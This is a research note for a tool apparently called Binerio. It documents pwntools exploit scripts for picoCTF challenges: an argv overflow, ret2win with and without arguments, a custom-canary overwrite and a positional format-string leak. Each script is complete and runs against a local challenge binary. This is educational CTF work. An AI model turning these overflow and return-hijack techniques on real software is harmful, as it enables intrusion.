# Research notes: practical picoCTF pwn exploit scripts

This note records the Python/pwntools solution patterns researched for the requested introductory categories, and how they map to Binerio. The references are public community writeups/mirrors, not official proof of an exploit against a live service. Use the challenge's supplied source and ELF as the authority: ports, offsets, symbols, prompts, compiler layouts, and remote instances can change. The samples below are **local-first templates**; they contain no live endpoint or flag.

## At a glance

| Category / sample | Core solution in public scripts | What Binerio automates | Important boundary |
| --- | --- | --- | --- |
| Basic overflow / picoCTF 2018 Buffer Overflow 0 | Pass an oversized `argv[1]`; the program's explicit SIGSEGV handler prints its flag. | Detects the matching `strcpy` + registered signal-handler shape, then creates a local process-argument trigger. | Not a return-address hijack and not an `nc`/TCP protocol. |
| Ret2win / picoCTF 2022 Buffer Overflow 1 | Find the saved-return offset, pack `win`'s address with `p32`, send it after the prompt. | Static pattern recognition and `p32` script generation for supported non-PIE, no-compiler-canary layouts. | Offset/address must match the exact ELF; i386 runtime was not available for local execution in this sandbox. |
| Ret2win with arguments + NX / Buffer Overflow 2 | Use `ROP(ELF).win(arg1, arg2)` or lay out `win`, a return slot, and cdecl arguments after the overflow. | Recovers the supported contiguous i386 immediate-checked arguments and emits a `p32` call frame. | NX blocks injected stack code, not a call to existing `win`; this is not general ROP discovery. |
| Stack canary / Buffer Overflow 3 | Public scripts often brute-force the 4-byte custom guard through the challenge's response oracle, then overwrite saved EIP. | For the disclosed challenge pattern, reads the supplied adjacent `canary.txt` and preserves its four bytes in the generated payload. | This is a custom application guard, not a random GCC/glibc TLS canary. Generic TLS-canary bypass is unsupported. |
| Basic format-string read / Format String 1 | Probe positional arguments (`%N$lx`/`%N$p`), decode leaked machine words little-endian, join the flag bytes. | Emits a bounded, read-only `%p` scanner (up to 64 positions, batches of 32). | This is a leak challenge. Do not confuse it with Format String 2-style `%n` writes. |

## 1. Basic overflow: process argument causes the intended crash

The 2018 Buffer Overflow 0 source takes `argv[1]`, copies it into a 16-byte local array with `strcpy`, and installs a `SIGSEGV` handler that prints the challenge's flag. A short local Python harness can trigger that success condition without calculating a saved-return offset:

```python
#!/usr/bin/env python3
from pathlib import Path
from pwn import *

elf = context.binary = ELF("./vuln", checksec=False)
challenge_dir = Path(elf.path).resolve().parent
io = process([elf.path, b"A" * 64], cwd=str(challenge_dir))
print(io.recvall(timeout=3).decode("latin-1", errors="replace"))
```

The actual size should be chosen from the supplied source/binary and checked locally. Public writeups for this sample describe the same oversized-argument-to-SIGSEGV-handler route; some use a cyclic string, but a cyclic offset is unnecessary when the handler itself is the success condition. This case is **distinct from ret2win**.

## 2. Ret2win: overwrite the saved return address

The 2022 Buffer Overflow 1 references demonstrate the usual i386 flow: inspect/measure the return-address offset, use the ELF's `win` symbol, pack it little-endian, and send the line after the program prompt. For the mirrored ELF used in this repo, static analysis found offset 44 and `win` at `0x080491f6`; prefer the symbol from the exact local ELF over copying a writeup's hard-coded address:

```python
#!/usr/bin/env python3
from pathlib import Path
from pwn import *

elf = context.binary = ELF("./vuln", checksec=False)
context.arch = "i386"
challenge_dir = Path(elf.path).resolve().parent
io = process(elf.path, cwd=str(challenge_dir))
offset = 44  # Confirm for this exact build; do not assume across compilers.
payload = b"A" * offset + p32(elf.symbols["win"])
io.sendlineafter(b"Please enter your string:", payload)
print(io.recvall(timeout=3).decode("latin-1", errors="replace"))
```

Community scripts also show a cyclic/corefile workflow (`cyclic`, inspect the crashed instruction pointer, then `cyclic_find`) before building the final payload. That is useful when debugging a local ELF, but is not required in a challenge whose layout is already established. Some binaries require a one-instruction `ret` alignment shim; verify the actual target if a locally correct payload fails remotely.

## 3. Ret2win with cdecl arguments; why NX is not the blocker

Buffer Overflow 2 requires calling `win(0xCAFEF00D, 0xF00DF00D)`. The researched pwntools solutions either construct that call with `ROP(elf).win(...)`, or spell out the i386 cdecl frame: `win` address, a dummy return address, then both 32-bit arguments. The repo's mirrored ELF analysis found offset 112. A concise local version using pwntools' ROP builder is:

```python
#!/usr/bin/env python3
from pathlib import Path
from pwn import *

elf = context.binary = ELF("./vuln", checksec=False)
context.arch = "i386"
challenge_dir = Path(elf.path).resolve().parent
rop = ROP(elf)
rop.win(0xCAFEF00D, 0xF00DF00D)
payload = b"A" * 112 + rop.chain()  # Confirm against this exact ELF.
io = process(elf.path, cwd=str(challenge_dir))
io.sendlineafter(b"Please enter your string:", payload)
print(io.recvall(timeout=3).decode("latin-1", errors="replace"))
```

The mirrored sample has NX enabled. That prevents executing bytes placed on the stack; it does **not** prevent returning to an existing executable function such as `win`. The script uses a short ROP-style call frame, not injected shellcode. If `ROP(elf).win(...)` cannot produce a valid chain for a different binary, inspect the ABI and use its actual function and argument layout rather than assuming this example generalizes.

## 4. Stack canary: distinguish disclosed custom guards from compiler TLS guards

For Buffer Overflow 3, the source reads a four-byte custom guard from an adjacent `canary.txt`, copies it into the stack frame, and compares the two values after the overflow. Several public scripts brute-force that guard byte-by-byte by reopening the challenge and watching for its “Stack Smashing” response. That is a published solution technique for an oracle, but it is unnecessary when the authorized local challenge directory already supplies the guard file. For the mirrored source shape, the local payload uses buffer-to-guard offset 64, guard width 4, and saved-return offset 84:

```python
#!/usr/bin/env python3
from pathlib import Path
from pwn import *

elf = context.binary = ELF("./vuln", checksec=False)
context.arch = "i386"
challenge_dir = Path(elf.path).resolve().parent
canary = (challenge_dir / "canary.txt").read_bytes()[:4]
assert len(canary) == 4
payload = b"A" * 64 + canary + b"B" * 16 + p32(elf.symbols["win"])
io = process(elf.path, cwd=str(challenge_dir))
io.sendlineafter(b"How Many Bytes will You Write Into the Buffer?\n> ", str(len(payload)).encode())
io.sendafter(b"Input> ", payload)
print(io.recvall(timeout=3).decode("latin-1", errors="replace"))
```

Use this only after confirming the custom `canary.txt` implementation and offsets in the supplied artifacts. Do **not** apply this to a normal compiler TLS canary: a random per-process guard is not recoverable from this file, and Binerio intentionally refuses generic canary-protected ret2win targets instead of inventing a bypass.

## 5. Basic format-string leak: positional reads and little-endian reconstruction

The Format String 1 source uses attacker-controlled input as the `printf` format. A public Python writeup probes positional `%N$lx` arguments, finds the word containing `picoCTF{`, then decodes subsequent 64-bit words in little-endian order. Binerio's implementation follows the same read-only idea with `%p`, bounded positions, and grouped probes. A simple local per-position sketch is:

```python
#!/usr/bin/env python3
from pathlib import Path
from pwn import *

elf = context.binary = ELF("./format-string-1", checksec=False)
challenge_dir = Path(elf.path).resolve().parent
prompt = b"Give me your order and I'll read it back to you:\n"
leaked = bytearray()
for index in range(1, 65):
    io = process(elf.path, cwd=str(challenge_dir))
    io.sendlineafter(prompt, f"%{index}$p".encode())
    io.recvuntil(b"Here's your order: ")
    token = io.recvline().strip().split()[0]
    try:
        if token.startswith(b"0x"):
            leaked.extend(int(token, 16).to_bytes(8, "little"))
    except (ValueError, OverflowError):
        pass
    io.close()
    if b"}" in leaked:
        break
print(bytes(leaked).split(b"}", 1)[0] + b"}")
```

This sketch assumes a repeatable positional stack layout and the 64-bit target used by this sample; inspect the exact output before treating a decoded byte sequence as a flag. The actual Binerio probe groups positions in batches of 32 to keep the local/remote session count bounded while retaining enough adjacent words to reconstruct the flag. It uses `%p` only. `%n` is a write primitive and belongs to a different problem shape; it is intentionally not used for this read-leak challenge.

## References consulted

- [HHousen/PicoCTF-2022 — Buffer Overflow 1 script](https://github.com/HHousen/PicoCTF-2022/blob/master/Binary%20Exploitation/buffer%20overflow%201/script.py) — pwntools cyclic/corefile offset measurement and `fit` to `win`.
- [HHousen/PicoCTF-2022 — Buffer Overflow 2 script](https://github.com/HHousen/PicoCTF-2022/blob/master/Binary%20Exploitation/buffer%20overflow%202/script.py) — `ROP(elf).win(0xCAFEF00D, 0xF00DF00D)` for the NX-enabled i386 target.
- [HHousen/PicoCTF-2022 — Buffer Overflow 3 script](https://github.com/HHousen/PicoCTF-2022/blob/master/Binary%20Exploitation/buffer%20overflow%203/script.py) — oracle-based byte-at-a-time canary recovery and ret2win payload.
- [Cajac/picoCTF-Writeups — Buffer Overflow 1](https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Binary_Exploitation/buffer_overflow_1.md) — explicit 44-byte i386 padding plus `p32(win)` example.
- [Cajac/picoCTF-Writeups — Format String 1](https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2024/Binary_Exploitation/format_string_1.md) — positional `%N$lx` probing and little-endian flag reconstruction.
- [Dvd848/CTFs — picoCTF 2018 Buffer Overflow 0](https://github.com/Dvd848/CTFs/blob/master/2018_picoCTF/buffer%20overflow%200.md) — oversized process argument causing the explicit signal-handler path.
- [picoCTF 2022 Buffer Overflow 3 writeup](https://yhwong20.github.io/posts/pico-buffer-overflow-3) — explains why the challenge guard is static and sourced from `canary.txt`.

The source repositories are community writeup mirrors. Some show historical host/port values or recovered flags; those are deliberately omitted here and should not be copied into a script. No remote service was contacted for this research or for the local tests documented in the main README.
